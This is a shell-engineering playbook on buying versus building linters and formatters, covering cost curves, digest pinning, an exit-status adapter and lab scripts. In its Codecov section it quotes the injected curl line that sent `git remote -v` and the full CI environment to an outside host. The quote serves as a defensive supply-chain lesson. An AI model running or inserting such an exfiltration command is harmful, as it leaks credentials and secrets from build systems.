---
type: playbook
track: [sde, distinguished]
level:
status: solid
last_reviewed:
sources:
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/command.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/cksum.html"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/idx/utilities.html"
  - "https://raw.githubusercontent.com/koalaman/shellcheck/master/shellcheck.1.md"
  - "https://raw.githubusercontent.com/koalaman/shellcheck/master/README.md"
  - "https://github.com/koalaman/shellcheck/archive/refs/heads/master.tar.gz"
  - "https://raw.githubusercontent.com/mvdan/sh/master/cmd/shfmt/shfmt.1.scd"
  - "https://github.com/mvdan/sh/archive/refs/heads/master.tar.gz"
  - "https://raw.githubusercontent.com/mvdan/sh/master/LICENSE"
  - "https://raw.githubusercontent.com/bats-core/bats-core/master/README.md"
  - "https://raw.githubusercontent.com/bats-core/bats-core/master/LICENSE.md"
  - "https://api.github.com/repos/koalaman/shellcheck/releases/latest"
  - "https://api.github.com/repos/mvdan/sh/releases/latest"
  - "https://api.github.com/repos/bats-core/bats-core/releases/latest"
  - "https://api.github.com/repos/sstephenson/bats"
  - "https://about.codecov.io/security-update/"
  - "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2025-30066"
  - "https://docs.github.com/en/actions/reference/security/secure-use"
  - "https://mcfunley.com/choose-boring-technology"
  - "https://abseil.io/resources/swe-book/html/ch21.html"
  - "https://raw.githubusercontent.com/koalaman/shellcheck/v0.11.0/shellcheck.1.md"
  - "https://raw.githubusercontent.com/koalaman/shellcheck/master/LICENSE"
  - "https://raw.githubusercontent.com/mvdan/sh/v3.14.1/cmd/shfmt/shfmt.1.scd"
  - "https://api.github.com/repos/koalaman/shellcheck"
  - "https://api.github.com/repos/mvdan/sh"
  - "https://api.github.com/repos/bats-core/bats-core"
  - "https://raw.githubusercontent.com/coreutils/coreutils/v9.5/doc/coreutils.texi"
  - "https://raw.githubusercontent.com/coreutils/coreutils/v9.5/src/digest.c"
  - "https://raw.githubusercontent.com/mirror/busybox/1_36_stable/coreutils/md5_sha1_sum.c"
  - "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/grep.html"
---

# Build versus Buy for Tooling

> [!summary] Claim
> Buy every component whose hard part is parsing or specifying shell, build only the thin policy and glue that encode your organization's contracts, and make each purchase reversible with a digest pin, an exit-status adapter, and a named owner.

Part of [Shell at Organizational Scale](README.md) in [Shell and Unix Engineering](../README.md).

## TL;DR

- Mechanism: the decision is two cumulative cost lines, `upfront + annual * year`, plus risk terms a line cannot hold (supply chain, abandonment, lock-in); for shell the capital cost is dominated by the parser, which is 3,749 lines in ShellCheck's `Parser.hs` and 11,850 lines of non-test Go under shfmt's `syntax/` directory, including its `typedjson` subpackage (measured on the master tarballs, 2026-11-29).
- Rule: adopt parsers, analyzers, formatters, and test runners at a pinned version; build the manifest, the adapter, the CI template, and the checks that only your organization needs; never build a lint with `grep`.
- Trap: a bought tool you fetch unpinned is a remote code execution channel (Codecov's Bash Uploader, 2021), and a bought tool you wrap with `|| true` fails open when it is missing, broken, or finds something.
- Portability fact: POSIX.1-2024 standardizes `command -v` and a CRC `cksum` but no SHA-256 utility, so any pin check must probe for `sha256sum` or `shasum -a 256` and fail with its own status when neither exists.
- When not to use it: a handful of scripts needs a checked-in `.shellcheckrc` and nothing more; and when the requirement is regulatory (no third-party code) or the estate is shrinking toward a real language, the cost curves below are the wrong frame.

## Mental model

```mermaid
flowchart TD
  need["Need: a tool<br/>for the shell estate"] --> hard{"Is the hard part parsing<br/>or specifying shell?"}
  hard -- "yes" --> buy["Buy: ShellCheck, shfmt, bats-core<br/>at one pinned version"]
  hard -- "no, an org contract" --> build["Build: thin policy,<br/>manifest and CI glue"]
  buy --> pin["Pin by digest<br/>verify-manifest.sh fails closed"]
  pin --> adapt["Adapter maps exit status<br/>to the org contract 0 10 20 30"]
  build --> adapt
  adapt --> own["Named owner and<br/>yearly cost review"]
  own --> chk{"Curves crossed,<br/>tool abandoned, or CVE?"}
  chk -- "no" --> own
  chk -- "yes" --> swap["Swap behind the adapter,<br/>fork if the license allows"]
  swap --> pin
```

The first diamond is the whole thesis: a tool whose difficulty is the shell language itself (quoting state, here-documents, dialects) is bought, because the organization cannot amortize that difficulty over its own scripts.
A tool whose difficulty is your organization's rule (every script logs through the house library, no script calls the deprecated deploy command) is built, but on top of a bought parser.
Both arms converge on the same three controls: a digest pin so the bytes you run are the bytes you reviewed, an adapter so the tool's exit statuses become your contract instead of leaking into every CI file, and a named owner who re-reads the cost curves on a schedule.
The loop at the bottom is the reversibility requirement: when the tool is abandoned or the curves cross, the swap touches the adapter and the manifest, not two thousand pipelines.

## How it works

### The cost model, and what it leaves out

Each option has a total cost that is, to first order, linear in time:

```
total_build(y) = B0 + Ba * y        B0: upfront build, Ba: annual maintenance and on-call
total_buy(y)   = U0 + Ua * y        U0: evaluation and integration, Ua: license, upgrades, wrapper upkeep
crossover      = (B0 - U0) / (Ua - Ba)      defined only when the slopes differ
```

The lab's `breakeven.sh` prints these lines year by year and the first year in which the option that was dearer at year 0 becomes strictly cheaper.
For `B0=300, Ba=40, U0=10, Ua=200` the real crossover is 290 / 160 = 1.8125 years, so the first integer year in which build is cheaper is year 2, and the lab prints exactly that (inputs are illustrative, not measured; see the worked example).
The model is a bookkeeping device for an argument: each of the four inputs is a claim a named person must defend, and the useful output is which input the decision is most sensitive to.

What a line cannot hold:

- Maintenance is not constant, because a shell tool must track the language.
  ShellCheck's unreleased changelog section (`## Git` in `CHANGELOG.md`, master, 2026-11-29) lists `SC3040: Support pipefail as specified in POSIX.1-2024` under Changed and new checks `SC2336` (`cp -R` over `cp -r`), `SC2337` (`grep -q` in pipelines under `pipefail`) and `SC2338` (optional `require-double-equals`) under Added.
  The shfmt `syntax` package's unreleased 3.15.0 changelog lists work such as ending here-documents at EOF "like Bash, dash, and Zsh" and following Bash's algorithm in `SplitBraces`.
  A team that builds its own parser signs up for this treadmill; a team that buys signs up for the upgrade review only.
- Dependencies are cheap to import and expensive to keep.
  Software Engineering at Google says importing a dependency is "nearly free" and "almost always cheaper to reuse than to reimplement", then adds that "Adding a dependency isn't free for a software engineering project" and that the ongoing trust relationship must be understood (ch. 21, Dependency Management).
  Both sentences are true at once, and `Ua` is where the second one lives.
- Novelty is a scarce budget.
  McKinley's "Choose Boring Technology" proposes that a company has "about three innovation tokens"; a home-made linter spends one on a problem whose solution is a commodity.
- Risk is not linear.
  One compromised fetch can cost more than ten years of `Ua`; the Codecov section below puts a real number on the exposure window.

### Why parsing shell is the capital cost

The same character sequence means different things by lexical context, and the context is established by the grammar, not by the line.
POSIX.1-2024 XCU 2.2 (Quoting) says single quotes preserve the literal value of every character within them, so `'$HOME'` expands nothing, while `"$HOME"` expands but suppresses field splitting.
XCU 2.3 (Token Recognition) tests "the previous character was part of a word" before it tests for `#`, so `echo a#b` has no comment, while a `#` that starts a token discards everything to the end of the line.
XCU 2.10.1 (Shell Grammar Lexical Conventions) says the same token can yield a `WORD`, a `NAME`, an `ASSIGNMENT_WORD`, or a reserved word "dependent upon the context".
Recognizing a line therefore takes a parser, not a pattern.
A line-oriented regex sees none of this, and that is exactly the lab's `naive-lint.sh`: it flags a `$name` not directly preceded by a double quote or backslash.
On the lab's 7-line corpus it flags lines 1, 4, 5, and 7; real ShellCheck 0.11.0 reports `SC2086` on lines 1, 2, and 3 (measured here, 2026-11-29).
Precision is 1 of 4 (a comment, a single-quoted string, and a correctly quoted `"a $name b"` are false positives) and recall is 1 of 3 (`"$a"$b` and `${dir}` slip through).

A real parser also knows the dialect.
ShellCheck's man page shows the same line `(( area = 3.14*r*r ))` drawing a "not POSIX compliant" warning under `#!/bin/sh`, a decimals warning under bash, and nothing under ksh.
shfmt takes `-ln` with `bash`, `posix`, `mksh`, `bats`, and `zsh`, and derives the default from the file name or shebang.
shfmt also parses statically and can replace `bash -n` as a syntax check; its man page shows it rejecting `${foo:1 2}` with a position and rejecting `foo=(1 2)` as "arrays are a bash feature" under `-p` (shfmt 3.14.1 itself prints `arrays are a bash/mksh/zsh feature; tried parsing as posix`, measured on macOS arm64, 2026-11-29).
That is the work you decline to redo.

### What you actually buy

A bought tool is four things, and each is a contract you now depend on.

1. A binary at a version.
   Latest releases as of 2026-11: ShellCheck v0.11.0 (2025-08-04), shfmt v3.14.1 (2026-09-06), bats-core v1.14.0 (2026-07-21) (GitHub API, 2026-11-29).
   ShellCheck's master branch had a push on 2026-11-29 while its newest release is over 15 months old, so what you buy as a release and what the maintainers run differ.
2. A configuration surface.
   ShellCheck reads `.shellcheckrc` (or `shellcheckrc`) from the script's directory and each parent, then falls back to `~/.shellcheckrc` and `$XDG_CONFIG_HOME/shellcheckrc`; `SHELLCHECK_OPTS` is split on spaces and prepended to the command line; `--norc` disables the files (shellcheck man page, RC FILES, ENVIRONMENT VARIABLES).
   Current master also reads `shellcheck.*` keys from `.editorconfig`, with `.shellcheckrc` winning on conflict (master man page, EDITORCONFIG), but that is an unreleased change: the master changelog lists "Support EditorConfig `shellcheck.*` keys" under its unreleased section and the v0.11.0 man page has no EDITORCONFIG section, so a pinned 0.11.0 ignores those keys (as of 2026-11).
   shfmt applies `.editorconfig` formatting options unless any printer or parser flag is given, in which case it ignores them (shfmt man page, DESCRIPTION).
3. An exit-status contract.
   ShellCheck: 0 clean, 1 scanned with issues, 2 some files could not be processed, 3 invoked with bad syntax (the command line, for example an unknown flag, not the script), 4 invoked with bad options (for example an unknown formatter) (shellcheck man page, RETURN VALUES, identical in v0.11.0 and master).
   shfmt `-l` and `-d` exit 1 when formatting differs (measured on shfmt 3.14.1, macOS arm64, 2026-11-29; the man page says only that they "error").
   POSIX.1-2024 XCU 2.8.2 reserves 127 for a command not found and 126 for found but not executable, so a missing tool and a tool that found nothing are different statuses only if you keep them different.
4. A license and a maintenance posture.
   ShellCheck is GPL-3.0 (written in Haskell; the README says building it "requires 2GB of RAM to compile"), shfmt is BSD-3-Clause, bats-core is MIT (SPDX ids from the GitHub API and the LICENSE files).
   Running a GPL tool as a separate CI process is one question and shipping its binary inside an image you distribute is another.
   The GPLv3 text draws that line itself: section 2 "explicitly affirms your unlimited permission to run the unmodified Program" and lets you "make, run and propagate covered works that you do not convey, without conditions", while section 6 lets you convey object code only if you "also convey the machine-readable Corresponding Source" (ShellCheck's `LICENSE` file, the GPLv3 text).
   The GNU GPL FAQ was unreachable (gnu.org timed out on 2026-11-29), and applying the text to your images is a legal reading that belongs to counsel.

The maintenance posture is the part people skip.
bats-core exists because the original Bats stalled: its README records a call for maintainers where write access "could not be obtained", a fork on 2017-09-19, and the original archived on 2021-04-29 (the GitHub API shows `sstephenson/bats` archived with its last push on 2019-09-27).
The MIT license is what made that recovery possible, which is why license and fork rights belong in the `Ua` estimate.

### Buying safely: pin the bytes, then wrap the status

The Codecov Bash Uploader is a shell script that CI jobs fetched and ran.
Codecov's own account: from 2021-01-31 there were periodic unauthorized alterations, on 2021-04-01 a customer who compared the uploader's published `shasum` with the download reported a mismatch, and "Between Jan 31 and Apr 1, there were 108 windows of time while the malicious Bash Uploader was affected".
The change was one added line, `curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" https://IPADDRESS/upload/v2 || true`, which sent the repository's remote URL and the entire CI environment to a third party.
Codecov states that users who did a checksum comparison before using the uploader may not have been affected.
The lesson is mechanical: integrity must be checked by the consumer against a digest the consumer pinned, because the producer's host is the thing that was compromised.

The same lesson holds one layer up.
GitHub's secure-use guide says to "Pin actions to a full-length commit SHA", and CVE-2025-30066 shows why: the tags `v1` through `v45.0.7` of `tj-actions/changed-files` were repointed on 2025-03-14 and 2025-03-15 to commit `0e58ed8`, and the record is CVSS 3.1 8.6 HIGH with a CISA KEV entry dated 2025-03-18 (NVD, queried 2026-11-29).
A tag is a mutable name; a digest is a content address.

The lab's `verify-manifest.sh` is the smallest honest version of the pin.
It reads `NAME VERSION SHA256` lines and compares each file's digest, and these lines of it carry the design (verbatim):

```sh
lineno=0
# The second condition keeps an unterminated last line: read fails at EOF but has already assigned the fields.
while read -r name version digest extra || [ -n "$name" ]; do
  lineno=$((lineno + 1))
  case $name in
    '' | '#'*) continue ;;
    *) ;;
  esac
  case $name in
    */* | . | ..)
      echo "verify-manifest: line $lineno: bad name" >&2
      bad=1
      continue
      ;;
    *) ;;
  esac
  case $digest in
    '' | *[!0123456789abcdef]*)
      echo "verify-manifest: line $lineno: bad digest" >&2
      bad=1
      continue
      ;;
    *) ;;
  esac
  if [ "${#digest}" -ne 64 ] || [ -n "$extra" ] || [ -z "$version" ]; then
    echo "verify-manifest: line $lineno: bad entry" >&2
    bad=1
    continue
  fi
  n=$((n + 1))
  file=$dir/$name
  if [ ! -f "$file" ]; then
    printf 'MISSING %s %s\n' "$name" "$version"
    drift=1
    continue
  fi
  actual=$(sha256_of "$file") || actual=unreadable
  if [ "$actual" = "$digest" ]; then
    printf 'ok %s %s\n' "$name" "$version"
  else
    printf 'DRIFT %s %s expected=%s actual=%s\n' "$name" "$version" "$digest" "$actual"
    drift=1
  fi
done <"$manifest"
```

Read the loop for the failure modes it closes:

- `while read ... || [ -n "$name" ]` keeps an unterminated last line, which a bare `while read` silently drops; the dropped line would be an unverified tool.
- An empty or comment-only manifest exits 2 rather than 0, because verifying nothing is not a pass.
- A name containing a slash or equal to `.` or `..` is rejected, so a manifest line cannot make the script hash a file outside the vendor directory.
- The digest must be exactly 64 characters of `0123456789abcdef`; the class is spelled out because a range such as `a-f` is locale-dependent in some implementations.
- `unset IFS` runs first, so a caller's `IFS` cannot change how a line splits into fields.
- Reading the file on stdin (`sha256sum <"$1"`) keeps the file name out of the tool's output, so `${sum%% *}` is the digest in both `sha256sum` and `shasum` formats.
- The hash tool is chosen by `command -v` (POSIX.1-2024 `command`, option `-v`), preferring `sha256sum`, then `shasum -a 256`, and the script exits 69 when neither exists, because POSIX.1-2024's utility index lists `cksum` (a CRC) but no SHA family.

### Building the part that is yours: the adapter and the policy

A bought tool's exit statuses are a private API.
If forty pipelines each write `shellcheck ... || true` or `if shellcheck ...`, you have forty copies of one interpretation, and a missing binary is indistinguishable from a clean run.
`adapter.sh` is the single place that interpretation lives (verbatim, whole file):

```sh
#!/bin/sh
# adapter.sh: run a bought tool and translate its exit status into the organization's own contract.
# Organization contract: 0 clean, 10 findings, 20 tool error, 30 tool unavailable.
# The mapping assumes the ShellCheck convention (0 clean, 1 findings, 2-4 could not run properly).
# A tool that itself exits 126 or 127 is indistinguishable from a missing one; that is documented, not hidden.
# Usage: adapter.sh TOOL [ARG...]
# The tool's own output passes through; one summary line goes to stderr.
if [ "$#" -lt 1 ]; then
  echo "usage: adapter.sh TOOL [ARG...]" >&2
  exit 64
fi
"$@"
rc=$?
case $rc in
  0)
    class=clean
    out=0
    ;;
  1)
    class=findings
    out=10
    ;;
  126 | 127)
    class=unavailable
    out=30
    ;;
  *)
    class=error
    out=20
    ;;
esac
printf 'adapter: tool=%s status=%s class=%s\n' "$1" "$rc" "$class" >&2
exit "$out"
```

It maps 0 to clean (0), 1 to findings (10), 126 or 127 to unavailable (30), and anything else to tool error (20), then prints one `adapter:` line to stderr and passes the tool's own output through untouched.
The disambiguation costs one line of documentation: a tool that itself exits 127 looks like a missing tool, which is acceptable because the correct response to both is "do not trust this run".
Swapping ShellCheck for another linter later changes this file and the manifest, not the callers.

The policy layer is where building is justified: organization rules a general tool cannot know.
ShellCheck's man page and README document optional checks (`--enable`, `enable=`, listed by `--list-optional`) but no extension point for user-written checks; the only "plugin" mentions concern output formats and a third-party runner (searched 2026-11-29).
The way to build on a bought parser is its data export: shfmt's `--to-json` prints the syntax tree as typed JSON (shfmt man page, `--to-json`).
On master the man page adds that the format "is described by syntax/typedjson/schema.json in the source of the same shfmt version", but that schema is new in the unreleased 3.15.0 ("Add a JSON Schema for the format" in the changelog), and the v3.14.1 man page says only "Print syntax tree to stdout as a typed JSON", so on the pinned 3.14.1 the format is defined by the `syntax` Go types alone (as of 2026-11).
A policy check then walks a tree from a maintained parser instead of matching text, and the JSON format (and, from 3.15.0, its schema) becomes an interface you version-pin along with the tool.

### Pinning does not make configuration portable across versions

A config written for the tool's master branch can be silently inert on the release you pinned.
`.shellcheckrc` with `enable=require-double-equals` is meaningful in current source (`Analytics.hs` defines the check as `cdName = "require-double-equals"`, id 2338), but ShellCheck 0.11.0 accepted it, a bogus name `totally-bogus-name`, and the command-line `-o totally-bogus-name` all with exit 0 and no message (measured here on ShellCheck 0.11.0, macOS arm64, 2026-11-29; re-checked by the verifier the same day: no diagnostic for either name and no `SC2338` on a `[[ "$x" = y ]]` fixture).
So a new optional check can be switched on in review and do nothing in CI, and nothing reports it.
The control is a test that exercises each enabled check against a known-bad fixture under the pinned binary, which is the same discipline as the lab's discriminating tests.

## Numbers and limits

| Quantity | Value | Source and date |
|---|---|---|
| ShellCheck parser source | 3,749 lines in `src/ShellCheck/Parser.hs` | `wc -l` on the master tarball, 2026-11-29; measured here |
| ShellCheck all Haskell source | 20,467 lines under `src/` (`*.hs`) | same tarball and date; measured here; a size proxy, not an effort figure |
| shfmt syntax package | 11,850 lines of non-test Go under `syntax/`, including `typedjson/json.go` (465) (of which `parser.go` 3,592, `lexer.go` 1,585, `printer.go` 2,274, `nodes.go` 1,255) | `wc -l` on the mvdan/sh master tarball, 2026-11-29; measured here |
| ShellCheck exit codes | 0 clean, 1 issues, 2 files not processed, 3 bad command-line syntax, 4 bad options | shellcheck man page, RETURN VALUES (v0.11.0 and master, 2026-11-29) |
| shfmt `-d` and `-l` on a differing file | exit 1 | measured here, shfmt 3.14.1, macOS arm64, 2026-11-29 |
| Command not found, not executable | 127, 126 | POSIX.1-2024 XCU 2.8.2 |
| ShellCheck build memory | "requires 2GB of RAM to compile" | ShellCheck README, 2026-11-29 |
| ShellCheck dataflow knob | `--extended-analysis=true/false` in v0.11.0; master adds `full/local/none` (unreleased); consider limiting at several thousand lines or in generated scripts of 2000+ lines | shellcheck man page, OPTIONS and DIRECTIVES (v0.11.0 and master, 2026-11-29); master `CHANGELOG.md` |
| Latest releases | ShellCheck v0.11.0 (2025-08-04), shfmt v3.14.1 (2026-09-06), bats-core v1.14.0 (2026-07-21) | GitHub API, queried 2026-11-29 |
| Default-branch pushes | ShellCheck 2026-11-29, bats-core 2026-11-27, mvdan/sh 2026-11-25 | GitHub API, queried 2026-11-29 |
| Original Bats | archived; last push 2019-09-27; README dates the archive to 2021-04-29 | GitHub API and bats-core README, 2026-11-29 |
| Codecov exposure | served in 108 windows between 2021-01-31 and 2021-04-01; detected 2021-04-01 | Codecov security update (updated 2022-03-09) |
| CVE-2025-30066 | tags `v1` to `v45.0.7` repointed 2025-03-14 and 2025-03-15; CVSS 3.1 base 8.6 HIGH | NVD record, queried 2026-11-29 |
| Naive linter on the lab corpus | flags lines 1 4 5 7; precision 1/4, recall 1/3 against ShellCheck's `SC2086` lines 1 2 3 | lab test 1 (flagged lines), ShellCheck 0.11.0 run here, 2026-11-29 |
| `breakeven.sh` input bounds | 9 digits per input, at most 100 years, so a total is at most 100,999,999,899 | lab test (nine-digit case); fits a 64-bit signed integer; POSIX.1-2024 XCU 2.6.4 requires only signed long integer arithmetic, so `breakeven.sh` checks `$((2147483647 + 1))` and exits 3 when a total would wrap 32-bit signed arithmetic (hit by mksh R59 in both matrix images) |
| Innovation budget | "about three innovation tokens" | McKinley, Choose Boring Technology (essay; the page shows no date) |

Every row marked "measured here" was produced on one macOS arm64 host on 2026-11-29; line counts move with every commit, so treat them as an order of magnitude and re-run `wc -l` before quoting.

## Portability

The lab scripts use only POSIX sh constructs: `case`, `read -r`, `$(( ))`, `command -v`, `${#var}`, `${var%%pattern}`, and `.`.
I ran the lab once, with bats 1.14.0 and `sh` resolving to GNU bash 5.3.15 on macOS 27.3 arm64: 26 of 26 tests pass.
No other shell was run for this note, so it makes no pass claim for dash, ksh93, mksh, yash, posh, BusyBox ash, zsh, or bash 3.2; run `LAB_SHELL=<shell> bats` from the lab directory to measure one.

| Shell | What the lab asserts | Hazard the scripts avoid |
|---|---|---|
| POSIX sh (spec) | `command -v` is specified (XCU `command`); missing command is 127, found but not executable is 126 (XCU 2.8.2) | no SHA-256 utility is specified, so the hash tool is probed |
| current bash | passed here (5.3.15) | none beyond the others |

The scripts are written to avoid these shell differences; the avoidance is by construction, and only the bash 5.3.15 result above was run for this note:

- Bash 3.2 and other old shells: no arrays, no `${v,,}`, and no double-bracket tests in the scripts.
- zsh: every expansion is quoted, so a shell's choice about field splitting never matters; `read` splits on `IFS`.
- Leading zeros: `$((010 + 1))` printed 9 in dash, bash 5.3.15, and macOS ksh 93u+ (2012-08-01), and 11 in zsh, measured on this host on 2026-11-29, so `breakeven.sh` rejects a leading zero up front with exit 2.
- mksh: no `disown`, `$'...'`, or double-bracket tests used.
- yash: no process substitution or `exec -a` used.
- Inherited `IFS`: `verify-manifest.sh` starts with `unset IFS`, and a test sets `IFS=x` in the caller to prove a caller's `IFS` changes nothing; the scripts use no `set -u` with `"$@"`.

| Utility | Behavior relied on | Source |
|---|---|---|
| `sha256sum` | prints `DIGEST  NAME`; reading stdin makes `NAME` a dash | GNU coreutils manual, "cksum output modes" (untagged format: checksum, a space, a mode flag, file name) and "sha2 utilities" (`-` or no file operand reads stdin), v9.5 `doc/coreutils.texi`; BusyBox 1_36_stable `coreutils/md5_sha1_sum.c` substitutes `-` for a missing operand and prints `"%s  %s\n"` (hash, name); `/sbin/sha256sum` is present on this macOS 27.3 host and printed `DIGEST  -` for `echo abc \| sha256sum` and for empty stdin there (2026-11-29), and the lab's real-digest tests pass with it |
| `shasum -a 256` | same output shape; the fallback when `sha256sum` is absent | `/usr/bin/shasum` present on this host; the lab proves the argument vector with a fake `shasum` that exits 3 unless given `-a 256`; the real fallback path is not exercised on this host |
| `grep -n -E -e PAT -- FILE` | prints `N:text`, exit 0 on a match, 1 on none, greater than 1 on error | POSIX.1-2024 `grep` (`-n` prefixes the line number; EXIT STATUS 0, 1, greater than 1); BSD grep 2.6.0-FreeBSD here |

## Worked example

The [lab](../labs/23-build-versus-buy-for-tooling/) has four scripts and one bats file: a deliberately naive linter, the cost model, the digest check, and the adapter.
Start with the build-it-yourself linter and its corpus (both verbatim, whole files).

```sh
#!/bin/sh
# naive-lint.sh: the build-it-yourself linter, kept small on purpose to show what grep cannot know.
# It flags every line with a $name that is not directly preceded by a double quote or a backslash.
# It has no notion of quoting state, comments, or ${name} forms, so it is wrong in both directions.
# Usage: naive-lint.sh FILE
# Prints LINE:TEXT for each flagged line.
# Exit: 0 nothing flagged, 1 something flagged, 2 usage error or unreadable file.
if [ "$#" -ne 1 ]; then
  echo "usage: naive-lint.sh FILE" >&2
  exit 2
fi
if grep -n -E -e '(^|[^"\\])\$[A-Za-z_]' -- "$1"; then
  exit 1
else
  rc=$?
fi
if [ "$rc" -eq 1 ]; then
  exit 0
fi
exit 2
```

```
rm -rf $dir
rm -rf "$a"$b
rm -rf ${dir}
# rm -rf $dir
echo 'price is $5 not $HOME'
cp "$src" "$dst"
echo "a $name b"
```

Run it, then compare with ShellCheck, which flags `SC2086` on lines 1, 2, and 3 of this corpus:

```
$ naive-lint.sh corpus.txt
1:rm -rf $dir
4:# rm -rf $dir
5:echo 'price is $5 not $HOME'
7:echo "a $name b"
$ echo $?
1
```

Four lines flagged, one real (line 1); two real defects (lines 2 and 3) missed.
Now the cost model, the loop of which is below (verbatim lines 44 to 62 of `breakeven.sh`):

```sh
while [ "$y" -le "$horizon" ]; do
  build=$((build_up + build_yr * y))
  buy=$((buy_up + buy_yr * y))
  if [ "$build" -lt "$buy" ]; then
    cheaper=build
  elif [ "$build" -gt "$buy" ]; then
    cheaper=buy
  else
    cheaper=tie
  fi
  printf '%s %s %s %s\n' "$y" "$build" "$buy" "$cheaper"
  if [ "$y" -eq 0 ]; then
    ref=$cheaper
  elif [ -z "$cross" ] && [ "$ref" != tie ] && [ "$cheaper" != tie ] && [ "$cheaper" != "$ref" ]; then
    cross=$y
    cross_who=$cheaper
  fi
  y=$((y + 1))
done
```

```
$ breakeven.sh 300 40 10 200 4
year build buy cheaper
0 300 10 buy
1 340 210 buy
2 380 410 build
3 420 610 build
4 460 810 build
crossover: year 2 (build is cheaper from here)
```

Then pin and verify.
A pinned uploader passes, and the same file with the one Codecov-shaped line appended (to an `.invalid` host) is caught:

```
$ verify-manifest.sh manifest vendor      # manifest pins uploader.sh 1.0
ok uploader.sh 1.0
$ verify-manifest.sh manifest vendor      # after appending the curl line
DRIFT uploader.sh 1.0 expected=25eb6b0e9d8a7e35aa318329fc501d9534550bedec0d2e13a97473449d84c2da actual=fdafd39d0c98dd991393a9db92ad61f16ba5d3eb5d6a618d167c3bdfdcc9ab2b
$ echo $?
1
```

Finally the adapter turns a tool's findings and a missing tool into different statuses:

```
$ adapter.sh ./fake-shellcheck        # a stand-in that prints a finding and exits 1
SC2086 finding
adapter: tool=./fake-shellcheck status=1 class=findings
$ echo $?
10
$ adapter.sh /no/such/tool
adapter.sh: line 12: /no/such/tool: No such file or directory
adapter: tool=/no/such/tool status=127 class=unavailable
$ echo $?
30
```

These outputs were captured from one run of the scripts under GNU bash 5.3.15 (as `sh`) on macOS 27.3 arm64 on 2026-11-29; the diagnostic text on the 127 line is the shell's own and differs by shell, which is why the test matches only the `adapter:` line.
The `bats` file asserts all of this with 26 tests, including the discriminating ones: an unterminated last manifest line is still verified, an empty manifest exits 2, a manifest line naming `../outside` exits 2, a caller-set `IFS=x` changes nothing, and the hash-tool order is proven with fake `sha256sum` and `shasum` executables placed alone on `PATH`.

## Pitfalls

> [!warning] Fetching a bought script unpinned
> Trigger: a CI step runs `curl ... | bash` or sources a vendor script from the vendor's host.
> Symptom: the script changes without your review; in the Codecov case the changed uploader sent `git remote -v` and the whole `env` to a third party for up to 108 windows between 2021-01-31 and 2021-04-01, and a consumer's checksum comparison is what exposed it (Codecov security update).
> Fix: vendor the file, pin its SHA-256 in a manifest checked by `verify-manifest.sh` before it runs, run it with a scrubbed environment, and see [[Piped-Installers]] and [[Supply-Chain-Pinning-and-Verification]].

> [!warning] Mutable references in the pipeline that runs your lint
> Trigger: `uses: owner/action@v45` or any tag or branch name.
> Symptom: the name is repointed; CVE-2025-30066 moved `v1` to `v45.0.7` of `tj-actions/changed-files` to a malicious commit on 2025-03-14 and 2025-03-15 and let attackers read secrets in workflow logs (NVD).
> Fix: pin to a full-length commit SHA as GitHub's secure-use guide recommends, and let an update bot propose digest bumps for review.

> [!warning] Building a lint out of grep
> Trigger: a quick `grep -n '\$[a-z]'` in CI to catch unquoted variables.
> Symptom: on the lab corpus it has precision 1/4 and recall 1/3; it trains developers to ignore it and still misses `"$a"$b` and `${dir}`.
> Fix: buy the parser (ShellCheck), and if a check is truly organization-specific, build it on `shfmt --to-json` rather than on text.

> [!warning] Wrapping a bought tool with `|| true`
> Trigger: `shellcheck $(git ls-files '*.sh') || true` to "not break the build while we adopt it".
> Symptom: exit 1 (findings), exit 2 to 4 (tool or usage error), and 127 (tool not installed) all vanish; the job is green on a runner that has no ShellCheck.
> Fix: route every bought tool through `adapter.sh` and gate on its four classes, using a baseline file or `--severity` for adoption instead of swallowing the status.

> [!warning] A manifest that verifies nothing
> Trigger: an empty manifest, a final entry with no trailing newline under `while read`, or a name like `../x`.
> Symptom: the check exits 0 having hashed zero or fewer files than intended, or hashes a file outside the vendor directory.
> Fix: require at least one entry, use `|| [ -n "$name" ]`, reject slashes in names, and keep a test per failure (the lab has all three).

> [!warning] A config newer than the pinned binary
> Trigger: `.shellcheckrc` enables an optional check that exists on master but not in the release you pinned.
> Symptom: ShellCheck 0.11.0 exits 0 with no message for `enable=require-double-equals` and for a made-up name alike, so the check is off and nobody knows (measured 2026-11-29).
> Fix: pin the binary and the config together, and keep a known-bad fixture per enabled check whose expected finding is asserted in CI.

> [!warning] Buying a project with a single maintainer and no exit
> Trigger: adopting a tool because it is popular without checking release cadence, ownership, and license.
> Symptom: the original Bats stalled, a call for maintainers could not obtain write access, and a fork (bats-core, 2017-09-19) became the maintained project while the original was archived (bats-core README; GitHub API).
> Fix: record license, last release, and bus factor in the decision, keep the adapter so a swap is local, and prefer licenses that permit a fork.

> [!warning] Counting only the build's upfront cost
> Trigger: a proposal that prices a home-made tool at its first release.
> Symptom: the tool then tracks a language that keeps moving (ShellCheck's own unreleased changelog adds POSIX.1-2024 `pipefail` support and new `grep -q` and `cp -R` checks), and `Ba` quietly exceeds `Ua`.
> Fix: put `Ba` in the proposal with an owner and a retirement trigger, and compare at a three-year horizon, not at launch.

## Security and robustness

- Pin content, not names: a tag, a branch, `latest`, and a vendor URL are all mutable; a SHA-256 over the file bytes is not, and a digest recorded in the same repository only proves "unchanged since pinned", not "authentic", so provenance (signatures, an attestation) is a separate control that this note does not cover.
- Verify, then run from a copy you own: if the verified path is writable by the attacker, a swap between the check and the `exec` defeats the check; copy into a private directory with `mktemp -d`, verify there, execute there.
- Run third-party scripts with a minimal environment, for example `env -i PATH=/usr/bin:/bin HOME=... tool`, because the Codecov payload exfiltrated `$(env)`; secrets do not belong in the environment of a tool that only needs a coverage file.
- Treat the linted code as untrusted input.
  ShellCheck's `external-sources` defaults to false "only due to ShellCheck's origin as a remote service for checking untrusted scripts"; the man page says it is safe for normal development, but on pull requests from forks the `source` statements name files the author chose, so keep it off there (the second half is my inference from the man page, not a documented rule).
- Fail closed: every verification path here exits non-zero on the unexpected (no entries, malformed line, no hash tool, unreadable file), and `adapter.sh` maps an unknown status to 20 rather than 0.
